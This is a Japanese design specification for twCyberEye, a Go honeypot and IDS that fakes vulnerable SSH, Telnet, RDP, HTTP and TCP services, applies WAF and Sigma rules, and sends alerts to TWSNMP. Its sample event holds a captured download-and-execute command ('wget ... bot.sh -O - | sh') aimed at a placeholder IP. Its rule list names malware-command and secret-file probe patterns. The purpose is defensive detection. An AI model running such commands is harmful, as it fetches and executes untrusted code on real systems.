# twCyberEye 仕様書 (SPEC.md)

## 1. プロジェクト概要

* **プロジェクト名**: `twCyberEye`
* **Goモジュール名**: `github.com/twsnmp/twcybereye`
* **目的**: インターネットやDMZ上に複数ポート（HTTP/HTTPS, SSH, RDP, Telnet, 汎用TCP等）を公開し、脆弱なソフトウェアを装ってサイバー攻撃・スキャンを引き受け、検知・攻撃元調査を行うマルチプロトコル型サイバー攻撃センサー（ハニーポットIDS）。HTTP/HTTPSについては既存Webサーバーの前段に配置するリバースプロキシ型WAF＋Sigmaセンサーとしても動作する。検知イベントはTWSNMPシリーズ（TWSNMP FC / FK / NEO）へ送信する。
* **動作形態**:
  * **サーバーモード（デフォルト）**: コンソールへ構造化ログを出力しつつ、TWSNMPへ通知する常駐センサー。
  * **TUIモード (`-tui`)**: センサー本体を稼働させながら、`twlogeye` 風のリアルタイム観測ダッシュボードをターミナルに表示する対話モード。

### 設計原則
1. **Pure Go / 単一バイナリ**: `CGO_ENABLED=0`（Go 1.25+）で完全静的リンクされた単一実行ファイルとして動作する。OWASP CRS、基本Sigmaルール、おとりHTML・バナー定義をすべてバイナリに埋め込み、外部ファイルなしでも即座に起動できること。
2. **絶対的な安全性（シェル実行ゼロ）**: 意図的に攻撃を受ける前提で設計する。いかなるプロトコル（SSH/Telnetの偽シェル等）においてもOSコマンド実行（`os/exec` 等）は一切行わず、純粋なメモリ上の応答シミュレーションのみを行う。コンテナは非rootユーザーかつシェルを含まない `distroless` イメージで動作させる。
3. **外部依存の最小化**: 標準ライブラリを優先し、依存パッケージは実績あるPure Goライブラリに限定する。
4. **耐DoS・安定稼働**: スキャナーによる大量接続やログ洪水でもメモリ枯渇・FD枯渇・TWSNMP負荷増大を起こさないこと。

---

## 2. システムアーキテクチャと処理パイプライン

```text
[Attackers / Scanners]
   ├─ HTTP/HTTPS (:80, :443) ──► Coraza WAF (OWASP CRS) + Decoy / ReverseProxy
   ├─ SSH        (:2222)     ──► 脆弱OpenSSH偽装 (認証採取 / 偽シェル / HASSH)
   ├─ RDP        (:3389)     ──► Windows Server風 X.224応答 (mstshash採取)
   ├─ Telnet     (:2323)     ──► 組み込みLinux/ルーター偽装 (ID/PW・コマンド採取)
   └─ TCP Decoy  (任意ポート) ──► FTP/SMTP/MySQL/SMB等の脆弱バナー応答 + ペイロード採取
                    │
                    ▼ (全プロトコルを統一イベント構造体へ正規化)
          [Sigma Rule Engine] (Pure Go / 内蔵＋外部YAML / SIGHUP無停止リロード)
                    │
                    ▼
       [Rate Limiter / Deduplicator] (同一IP+ルール間引き / suppressed集計)
                    │
                    ▼
       [Async Enrichment Worker] (TTLキャッシュ付き: PTR / GeoIP・ASN / RDAP / 脅威Intel)
                    │
         ┌──────────┴──────────┬────────────────────┐
         ▼                     ▼                    ▼
  [TWSNMP Reporter]    [Stdout JSON Log]     [TUI Dashboard (-tui)]
  (Syslog / MQTT)      (サーバーモード時)    (リアルタイム統計・詳細表示)
```

---

## 3. ディレクトリ構成

```text
twcybereye/
├── cmd/
│   └── twcybereye/
│       └── main.go                 # エントリポイント、フラグ/YAML設定読込、シグナル処理、モード分岐
├── internal/
│   ├── config/
│   │   └── config.go               # CLIフラグ・環境変数・オプションYAML設定の統合管理
│   ├── event/
│   │   └── event.go                # 全プロトコル共通イベント構造体、重要度正規化、JSON/KV変換
│   ├── sensor/
│   │   ├── manager.go              # 各プロトコルリスナーの起動・停止・接続数上限管理
│   │   ├── http/
│   │   │   ├── server.go           # HTTP/HTTPSリスナー、TLS (self/cert/acme/none)、PROXY protocol
│   │   │   ├── realip.go           # 実IP抽出 (remote / cf / xff / proxy)
│   │   │   ├── handler.go          # Coraza評価・Sigma評価・Decoy/Proxy分岐
│   │   │   ├── proxy.go            # 既存Web前段用リバースプロキシ (httputil.ReverseProxy)
│   │   │   └── templates/          # //go:embed おとりHTML (404 / 脆弱WordPress / ルーター管理画面等)
│   │   ├── ssh/
│   │   │   ├── server.go           # 脆弱OpenSSHバナー偽装、認証情報採取、HASSH算出
│   │   │   └── fakeshell.go        # OS非実行の中対話偽シェル（入力コマンド・URL採取）
│   │   ├── rdp/
│   │   │   └── server.go           # X.224 Connection Request解析 (mstshash抽出) と偽装Confirm応答
│   │   ├── telnet/
│   │   │   └── server.go           # login:/Password:偽装、Mirai系コマンド・ペイロード採取
│   │   └── tcp/
│   │       └── server.go           # 汎用TCPセンサー (FTP/SMTP/MySQL/SMB等の脆弱バナー＋生データ採取)
│   ├── waf/
│   │   └── coraza.go               # Coraza WAF初期化、coraza-coreruleset埋め込み、カスタムルール読込
│   ├── sigma/
│   │   ├── engine.go               # Pure Go Sigma評価エンジン、プリコンパイル、atomicリロード
│   │   ├── types.go                # Sigmaルール構造体
│   │   └── rules/                  # //go:embed 内蔵Sigmaルール群 (Web / SSH / Telnet / RDP)
│   ├── enrich/
│   │   ├── enricher.go             # 非同期ワーカー、LRU+TTLキャッシュ (重複照会防止)
│   │   ├── ptr.go                  # 逆引きDNS (タイムアウト付き)
│   │   ├── geoip.go                # MaxMind / DB-IP (.mmdb) 参照 (国・都市・ASN・組織名)
│   │   └── rdap.go                 # RDAP (WHOIS後継JSON) 照会 (オプション・レート制限付き)
│   ├── ratelimit/
│   │   └── limiter.go              # 同一(src_ip, protocol, engine, rule_id)の間引きとsuppressed集計
│   ├── reporter/
│   │   ├── reporter.go             # マルチレポーター（非同期チャネルによるファンアウト）
│   │   ├── syslog.go               # Syslog (UDP/TCP, RFC5424/RFC3164) 送信
│   │   ├── mqtt.go                 # MQTT送信（オプション）
│   │   └── stdout.go               # 標準出力JSONログ
│   └── tui/
│       ├── app.go                  # twlogeye/twsla風 TUIアプリケーション本体 (bubbletea / lipgloss)
│       ├── dashboard.go            # ステータスバー、チャート(ntcharts)、ランキング、ログテーブル(bubbles)
│       └── detail.go               # 選択イベントの詳細モーダル (Enrichment情報・ペイロード表示)
├── Dockerfile                      # マルチステージビルド (golang -> distroless/static-debian12:nonroot)
├── mise.toml                       # miseによるツール管理・ビルド・テスト・コンテナ生成タスク (twsnmpneo準拠)
├── go.mod
├── go.sum
├── README.md
└── SPEC.md
```

---

## 4. 機能仕様

### 4.1 マルチプロトコルセンサーと脆弱ソフト偽装 (`internal/sensor`)

各プロトコルは個別に有効/無効および待ち受けポートを設定可能とする。すべてのリスナーに同時接続数上限（例：プロトコルあたり最大256接続）と読み書きタイムアウトを設ける。

#### A. HTTP / HTTPS センサー兼リバースプロキシ (`internal/sensor/http`, `internal/waf`)
* **TLSモード (`-http-tls`)**: `self`（起動時メモリ上でECDSA P-256自己署名生成、デフォルト）/ `cert` / `acme`（Let's Encrypt自動取得）/ `none`（Cloudflare Tunnel等向け平文HTTP）。
* **実IP復元 (`-real-ip`)**: `remote` / `cf`（`CF-Connecting-IP`）/ `xff`（`X-Forwarded-For`）/ `proxy`（`go-proxyproto`）。
* **Coraza WAF**: `coraza/v3` + `coraza-coreruleset/v4`（`coreruleset.FS` 埋め込み）+ `-waf-custom-rules`（外部 `.conf` 追加読込）。`SecResponseBodyAccess Off` をデフォルトとし、`-waf-mode` で `detect`（DetectionOnly）/ `block`（On: 403返却）を切替可能。
* **脆弱ソフト偽装（`-upstream` 未指定時）**:
  * `-http-decoy` によりおとりプロファイルを選択可能:
    * `404`（デフォルト・最小サイズ）
    * `vuln-wp`: 古いWordPress（`wp-login.php` やメタタグに旧バージョン表記、`Server: Apache/2.4.49 (Unix)` 等の偽装ヘッダ）
    * `vuln-router`: 古いネットワーク機器・VPN機器風のログイン画面
    * `vuln-iis`: 古いIIS（`Server: Microsoft-IIS/7.5`）風の応答
  * 攻撃者へ返すレスポンスサイズは極小に抑え、増幅攻撃・Egress課金を防止する。
* **既存Web前段リバースプロキシ（`-upstream` 指定時）**:
  * `httputil.ReverseProxy` でバックエンドへ転送。`Rewrite` で `SetURL` / `SetXForwarded` / `Host` を適切に引き継ぐ。
  * Coraza・Sigma評価用に `maxBodyBytes`（デフォルト64KB）まで読み込んだ `r.Body` は、`io.MultiReader(bytes.NewReader(peeked), origBody)` で復元してから転送し、大容量アップロードの途中切れを防ぐ。
  * `-upstream-insecure` で自己署名バックエンドへの接続に対応。

#### B. SSH ハニーポット (`internal/sensor/ssh`)
* Pure Goの `golang.org/x/crypto/ssh` を使用（ホスト鍵は起動時にメモリ上で自動生成、またはファイル指定）。
* **脆弱バナー偽装**: デフォルトで `SSH-2.0-OpenSSH_7.2p2 Ubuntu-4ubuntu2.8`（設定で変更可）を返答。
* **採取情報**: クライアントバージョン文字列、試行された **ユーザー名・パスワード**、公開鍵認証のフィンガープリント、可能であればKEXパラメータから **HASSH** を算出。
* **動作モード**:
  * `auth-only`（デフォルト）: 認証情報を記録して常に認証失敗を返す（低対話・高安全）。
  * `fake-shell`: 特定回数後（または初回）に認証成功を装い、`root@server:~# ` の偽プロンプトを表示。攻撃者が入力したコマンド（`uname -a`, `wget ...`, `curl ...` 等）をすべて記録し、あらかじめ定義した無害な静的文字列のみを返す（実OSコマンドは一切実行しない）。

#### C. RDP ハニーポット (`internal/sensor/rdp`)
* TCP（デフォルト未有効、有効時 `:3389`）で待ち受け、TPKT + X.224 Connection Request（CR）パケットをPure Goで解析。
* **採取情報**: `Cookie: mstshash=<username>`（ログイン試行ユーザー名）、要求プロトコルフラグ（標準RDP / TLS / CredSSP）、BlueKeep等のスキャン特徴。
* **脆弱偽装応答**: Windows Server 2012/2016 風の X.224 Connection Confirm（CC）を返してハンドシェイクを誘い、後続データを記録後に安全に切断する。

#### D. Telnet ハニーポット (`internal/sensor/telnet`)
* 組み込みLinux/ルーター風のバナーと `login:` / `Password:` プロンプトを返答。
* IoTマルウェア（Mirai等）が送り込む資格情報およびログイン後のコマンド列（ダウンロードURLやペイロード）を採取し、偽プロンプトで無害に応答して切断する。

#### E. 汎用TCPデコイ (`internal/sensor/tcp`)
* 設定で任意ポートと偽装バナーの組を複数指定可能（例：`21:220 (vsFTPd 2.3.4)\r\n`, `3306:5.5.62-0ubuntu0.14.04.1`, `25:220 mail.example.com ESMTP Postfix`）。
* 接続確立時にバナーを送信し、クライアントから送られてきた初期ペイロード（最大4KB）をHex/ASCII文字列として記録・Sigma評価する。

---

### 4.2 Sigma ルール評価エンジン (`internal/sigma`)
* **Pure Go実装**: 単一イベントの `detection`（`selection` / `filter` / `condition`）を高速評価。
* **対応モディファイア・演算**: `contains`, `startswith`, `endswith`, `re`, `all`, `base64`, 大文字小文字無視、`and`/`or`/`not`/`1 of ...`/`all of ...`/括弧。
* **起動時プリコンパイル & 無停止リロード**: 内蔵ルール（`//go:embed rules/*.yml`）と外部ルール（`-sigma-dir`）を事前コンパイルし、`atomic.Pointer` で保持。`SIGHUP` で無停止リロード（不正YAMLは警告を出してスキップ）。
* **クロスプロトコル評価フィールド**:
  * 共通: `protocol`, `c-ip`, `dst_port`, `payload`, `username`, `password`, `command`, `client_banner`
  * Web (`webserver` 準拠): `cs-method`, `cs-host`, `cs-uri-stem`, `cs-uri-query`, `cs-uri`, `cs-User-Agent`, `cs-Referer`, `cs-body`, `coraza_matched`, `coraza_rule_ids`, `coraza_anomaly_score`
* **標準内蔵Sigmaルール（初期セット）**:
  1. Webスキャナー・攻撃ツール検知（`sqlmap`, `nuclei`, `nikto`, `zgrab`, `masscan` 等）
  2. Web機密ファイル・CVE探索（`/.env`, `/.git/config`, `/wp-config.php`, `/vendor/phpunit/`, `/+CSCOE+/logon.html` 等）
  3. SSH/Telnet 既知デフォルト資格情報・マルウェアコマンド検知（`root/admin`, `wget http`, `chmod +x`, `/tmp/` 実行試行等）
  4. RDP 不審ユーザー名・スキャン検知（`Administrator`, `mstshash` 異常長等）

---

### 4.3 攻撃元情報の自動調査 / Enrichment (`internal/enrich`)
* **非同期処理とキャッシュ**: センサーの応答を遅延させないよう、検知イベントは非同期ワーカーでエンリッチメントを行う。同一IPへの重複照会を防ぐため、メモリ内TTLキャッシュ（デフォルト最大10,000 IP、TTL 24時間）を使用する。
* **調査項目**:
  1. **逆引きDNS (PTR)**: デフォルト有効。`net.Resolver.LookupAddr` に短いタイムアウト（例：`1.5s`）を設定してホスト名を取得。
  2. **GeoIP / ASN (ローカルMMDB)**: `-geoip-city` / `-geoip-asn` に MaxMind GeoLite2 または DB-IP の `.mmdb` ファイルを指定した場合、国コード（`country`）・都市（`city`）・ASN番号（`asn`）・組織名（`org`）をオフラインで高速付与。
  3. **RDAP 照会 (`-enrich-rdap`)**: デフォルト無効（オプション有効化）。IANAブートストラップまたは各RIRのRDAPエンドポイントへHTTPS GETを行い、IPブロック名・割り当て組織・国コードを取得（外部API負荷防止のため厳格なレート制限：例 1req/sec を設ける）。
  4. **脅威インテリジェンス (任意)**: `-abuseipdb-key` が指定された場合のみ、AbuseIPDBスコアをキャッシュ付きで照会。

---

### 4.4 レート制限・重複間引き (`internal/ratelimit`)
* 同一 `(src_ip, protocol, engine, rule_id)` について `-rate-window`（デフォルト `10s`）内の重複通知を抑制し、次回通知時に `suppressed` フィールドとして件数を付与する。
* エントリ数上限（例：20,000件）と定期GCによりメモリリークを防止する。

---

### 4.5 統一イベントスキーマとTWSNMP通知 (`internal/reporter`)

```json
{
  "timestamp": "2026-12-27T04:30:00Z",
  "sensor": "twCyberEye",
  "protocol": "ssh",
  "dst_port": 2222,
  "engine": "honeypot+sigma",
  "action": "detect",
  "severity": "high",
  "rule_id": "sigma-ssh-mirai-cmd",
  "rule_title": "Suspicious Malware Download Command via SSH/Telnet",
  "tags": ["attack.execution", "honeypot"],
  "src_ip": "203.0.113.45",
  "src_port": 54321,
  "attacker": {
    "ptr": "scanner.example.net",
    "country": "US",
    "city": "Ashburn",
    "asn": 14061,
    "org": "DigitalOcean, LLC",
    "rdap_name": "DIGITALOCEAN-ASN"
  },
  "detail": {
    "client_banner": "SSH-2.0-libssh_0.8.1",
    "hassh": "ec7378c1a92f5a8dde7e8b7a1ddf33d1",
    "username": "root",
    "password": "password123",
    "command": "wget [http://203.0.113.99/bot.sh](http://203.0.113.99/bot.sh) -O - | sh"
  },
  "suppressed": 0
}
```

* HTTP検知時は `detail` 内に `method`, `host`, `uri`, `query`, `ua`, `anomaly_score`, `coraza_rule_ids` を格納する。
* **送信先**:
  * **Syslog (`-syslog`)**: `udp://host:514` または `tcp://host:514`。JSONまたはKey-Value（`-format kv`）で送信。
  * **MQTT (`-mqtt`)**: 指定トピック（デフォルト `twcybereye/alerts`）へJSONをPublish。
  * **Stdout**: サーバーモード時は1行1JSONで標準出力へ出力（TUIモード時は画面崩れ防止のため標準出力を停止し、TUIバッファへ流す）。
* **非同期送信**: バッファ付きチャネル（サイズ2048）でワーカー送信し、送信先遅延がセンサー本体をブロックしないようにする。

---

### 4.6 TUIモード (`-tui`, `internal/tui`)

`twlogeye` や `twsla` で採用されている以下の Pure Go TUI パッケージ群を用いて、`twlogeye` の操作感・視認性を意識したダークテーマのリアルタイム監視画面を実装する。

* `github.com/charmbracelet/bubbletea`（Elm Architecture ベースの TUI アプリケーション基盤）
* `github.com/charmbracelet/bubbles`（テーブル・テキスト入力・ビューポート等の UI コンポーネント）
* `github.com/charmbracelet/lipgloss`（レイアウト・ボーダー・ダークテーマ配色）
* `github.com/NimbleMarkets/ntcharts`（検知イベント数の時系列スパークライン・チャート描画）

* **画面レイアウト**:
  ```text
  ┌─────────────────────────────────────────────────────────────────────────┐
  │ twCyberEye v0.1.0 | Up: 02:15:30 | Ports: 443,2222,3389 | 128 evt (4/m) │
  ├───────────────────────┬─────────────────────────────────────────────────┤
  │ [Protocols]           │ [Realtime Attack Events] (↑/↓:選択 Enter:詳細)  │
  │  HTTP  :   72         │ TIME     PROTO  SRC_IP (CC)     SEV  SUMMARY    │
  │  SSH   :   41         │ 04:30:01 SSH    203.0.113.45 US HIGH root/pass..│
  │  RDP   :   10         │ 04:29:58 HTTPS  198.51.100.2 CN CRIT SQLi 942100│
  │  Telnet:    5         │ 04:29:40 RDP    192.0.2.10   RU MED  mstshash.. │
  ├───────────────────────┤                                                 │
  │ [Top Attackers]       │                                                 │
  │  203.0.113.45 (US) 34 │                                                 │
  │  198.51.100.2 (CN) 19 │                                                 │
  ├───────────────────────┤                                                 │
  │ [Top Rules / Creds]   │                                                 │
  │  942100 (SQLi)     22 │                                                 │
  │  root / 123456     15 │                                                 │
  └───────────────────────┴─────────────────────────────────────────────────┘
  │ [q]Quit  [Enter]Detail  [/]Filter  [p]Pause  [c]Clear  [Tab]Pane        │
  └─────────────────────────────────────────────────────────────────────────┘
  ```
* **機能**:
  * イベントリストはリングバッファ（最大1,000〜2,000件）で保持し、メモリ使用量を一定に保つ。
  * 重要度に応じた色分け（`critical`: 赤、`high`: 橙/マゼンタ、`medium`: 黄、`low/info`: シアン/白）。
  * 行を選択して `Enter` を押すと、攻撃元のEnrichment情報（PTR, Country, ASN, Org, RDAP）、試行資格情報、生ペイロード、マッチしたCoraza/Sigmaルール詳細をモーダル表示。
  * `/` キーでプロトコル・IP・ルール名によるインクリメンタルフィルタリング、`p` キーで表示の一時停止（裏での収集・TWSNMP送信は継続）。

---

## 5. 設定（CLIフラグ・環境変数・YAML設定ファイル）

単体起動の手軽さ（CLIフラグ）と、マルチプロトコルの細かな設定（`-config config.yaml`）の両方に対応する。優先順位は `CLIフラグ > 環境変数 (TWCYBEREYE_*) > YAML設定ファイル > デフォルト値` とする。

| フラグ | 環境変数 | デフォルト | 説明 |
|---|---|---|---|
| `-config` | `TWCYBEREYE_CONFIG` | `""` | YAML設定ファイルパス（任意） |
| `-tui` | `TWCYBEREYE_TUI` | `false` | TUIダッシュボードモードで起動 |
| `-http-listen` | `TWCYBEREYE_HTTP_LISTEN` | `:443` | HTTP/HTTPS待ち受けアドレス（空文字で無効） |
| `-http-tls` | `TWCYBEREYE_HTTP_TLS` | `self` | TLSモード (`self` / `cert` / `acme` / `none`) |
| `-http-decoy` | `TWCYBEREYE_HTTP_DECOY` | `404` | Webおとりプロファイル (`404` / `vuln-wp` / `vuln-router` / `vuln-iis`) |
| `-upstream` | `TWCYBEREYE_UPSTREAM` | `""` | 既存Web前段リバースプロキシ先URL |
| `-upstream-insecure` | `TWCYBEREYE_UPSTREAM_INSECURE` | `false` | バックエンドHTTPSのTLS検証をスキップ |
| `-real-ip` | `TWCYBEREYE_REAL_IP` | `remote` | 実IP取得元 (`remote` / `cf` / `xff` / `proxy`) |
| `-waf-mode` | `TWCYBEREYE_WAF_MODE` | `detect` | Corazaモード (`detect` / `block`) |
| `-waf-paranoia` | `TWCYBEREYE_WAF_PARANOIA` | `1` | OWASP CRS Paranoia Level (`1`〜`4`) |
| `-waf-custom-rules` | `TWCYBEREYE_WAF_CUSTOM_RULES` | `""` | 外部カスタムWAFルールファイル (`.conf`) |
| `-ssh-listen` | `TWCYBEREYE_SSH_LISTEN` | `""` | SSH待ち受けアドレス（例: `:2222`、空文字で無効） |
| `-ssh-banner` | `TWCYBEREYE_SSH_BANNER` | `SSH-2.0-OpenSSH_7.2p2` | SSH偽装バナー |
| `-ssh-mode` | `TWCYBEREYE_SSH_MODE` | `auth-only` | SSH動作モード (`auth-only` / `fake-shell`) |
| `-rdp-listen` | `TWCYBEREYE_RDP_LISTEN` | `""` | RDP待ち受けアドレス（例: `:3389`、空文字で無効） |
| `-telnet-listen` | `TWCYBEREYE_TELNET_LISTEN` | `""` | Telnet待ち受けアドレス（例: `:2323`、空文字で無効） |
| `-tcp-decoys` | `TWCYBEREYE_TCP_DECOYS` | `""` | 汎用TCPデコイ（例: `2121=ftp,3306=mysql` またはYAMLで詳細定義） |
| `-sigma-dir` | `TWCYBEREYE_SIGMA_DIR` | `""` | 外部Sigmaルールディレクトリ |
| `-enrich-ptr` | `TWCYBEREYE_ENRICH_PTR` | `true` | 攻撃元IPの逆引きDNS調査を有効化 |
| `-geoip-city` | `TWCYBEREYE_GEOIP_CITY` | `""` | GeoIP City MMDBファイルパス |
| `-geoip-asn` | `TWCYBEREYE_GEOIP_ASN` | `""` | GeoIP ASN MMDBファイルパス |
| `-enrich-rdap` | `TWCYBEREYE_ENRICH_RDAP` | `false` | RDAPによるIP組織情報照会を有効化 |
| `-rate-window` | `TWCYBEREYE_RATE_WINDOW` | `10s` | 同一イベントの間引き時間窓 |
| `-syslog` | `TWCYBEREYE_SYSLOG` | `""` | Syslog送信先 (`udp://ip:514` / `tcp://ip:514`) |
| `-mqtt` | `TWCYBEREYE_MQTT` | `""` | MQTTブローカーURL (`tcp://ip:1883`) |
| `-mqtt-topic` | `TWCYBEREYE_MQTT_TOPIC` | `twcybereye/alerts` | MQTTトピック |
| `-format` | `TWCYBEREYE_FORMAT` | `json` | 出力フォーマット (`json` / `kv`) |
| `-version` | - | `false` | バージョン表示して終了 |

---

## 6. セキュリティ・非機能要件

* **タイムアウトと上限**:
  * HTTP: `ReadHeaderTimeout: 5s`, `ReadTimeout: 10s`, `WriteTimeout: 10s`（設定可）, `IdleTimeout: 30s`, `MaxHeaderBytes: 16KB`
  * SSH/RDP/Telnet/TCP: 接続あたり最大維持時間 `30s`（偽シェル時最大 `60s`）、プロトコル別同時接続上限（デフォルト256）をセマフォで強制。
* **グレースフルシャットダウン**: `SIGINT` / `SIGTERM` 受信時に全リスナーを閉じ、通知キューのフラッシュとTUI端末状態の正常復帰を行ってから終了する。
* **ビルド・タスク管理 (`mise.toml`)**:
  * `twsnmpneo` の `mise.toml` を参考に、`mise` でツールバージョン管理およびビルド・テスト・配布タスクを一元化する。
  * `[tools]` セクションで Go バージョン（`go = "1.27"`）を指定する。
  * 主なタスク:
    * `mise run build`: `CGO_ENABLED=0` でリリース用静的バイナリを `./bin/twcybereye` に出力する。`twsnmpneo` と同様に `VERSION` / `COMMIT` 環境変数および `--version`/`-v`, `--commit`/`-c` オプションを受け取り、`-trimpath -ldflags "-s -w -X main.version=${VERSION} -X main.commit=${COMMIT}"` でバージョン情報を埋め込む。
    * `mise run build-debug`: デバッグ用バイナリを `./bin/twcybereye` に出力する。
    * `mise run test`: `go test -race -v ./...` を実行する。
    * `mise run check`: `gofmt -s -w .` および `go vet ./...` を実行する。
    * `mise run build-all`: Linux / macOS / Windows 向け `CGO_ENABLED=0` クロスコンパイルを行う。
    * `mise run docker`: マルチステージ `Dockerfile` によるコンテナイメージをビルドする。
* **コンテナ要件 (`Dockerfile`)**:
  * ビルド: `golang:1.27-alpine`（`go.mod` のバージョンに合わせる）で `CGO_ENABLED=0 go build -trimpath -ldflags="-s -w"`
  * 実行: `gcr.io/distroless/static-debian12:nonroot`
  * 非rootポート（例: `8443`, `2222`, `3389`, `2323`）で待ち受け、Docker/ルーター側で標準ポートへマッピングする運用を推奨。

---

## 7. テスト要件

1. **単体テスト (`go test ./...`)**:
   * `internal/waf`: SQLi / XSS / パストラバーサル検知、`-waf-custom-rules` 除外動作。
   * `internal/sigma`: 内蔵YAMLロード、モディファイア・論理式評価、不正YAMLスキップ、マルチプロトコルフィールド評価。
   * `internal/sensor/ssh`: 脆弱バナー応答、ID/PW採取、偽シェルの安全なコマンド採取（実コマンド非実行）。
   * `internal/sensor/rdp`: 疑似TPKT/X.224パケットからの `mstshash` 抽出とConfirm応答。
   * `internal/enrich`: キャッシュヒット確認、タイムアウト時の非ブロック動作。
   * `internal/ratelimit`: 重複抑制と `suppressed` カウント。
2. **結合テスト**:
   * モックUDP Syslogサーバーを起動し、HTTP攻撃・SSH認証試行・Telnet入力のそれぞれが統一JSONスキーマでSyslog受信できること。
   * リバースプロキシモードで正常転送、`-waf-mode block` の403遮断、および `-max-body` 超過ボディの無欠損転送を確認すること。
   * `SIGHUP` による外部Sigmaルール追加の無停止反映を確認すること。

---

## 8. 実装フェーズ

* **Phase 1 (コア基盤 + HTTP/SSH MVP)**:
  * プロジェクト初期化、`mise.toml` 基本タスク整備、設定管理、統一イベント、HTTP/HTTPS（Coraza埋め込み＋自己署名TLS＋脆弱おとり応答）、SSHハニーポット（`auth-only`）、Syslog/Stdoutレポーター、基本テスト。
* **Phase 2 (Sigma統合 + マルチプロトコル + Enrichment)**:
  * Pure Go Sigmaエンジン（内蔵ルール＋`SIGHUP` リロード）、RDP/Telnet/汎用TCPセンサー、SSH偽シェル、レート制限、攻撃元Enrichment（PTR / GeoIP MMDB / RDAP＋TTLキャッシュ）。
* **Phase 3 (TUIモード + リバースプロキシ + 配布基盤)**:
  * `twlogeye`/`twsla` 準拠の TUIダッシュボード（`-tui`, `bubbletea`/`bubbles`/`lipgloss`/`ntcharts`）、既存Web前段リバースプロキシ（`-upstream`）、ACME自動TLS、MQTT送信、`Dockerfile`（Distroless）、`mise.toml` 配布タスク（クロスコンパイル・コンテナビルド）。
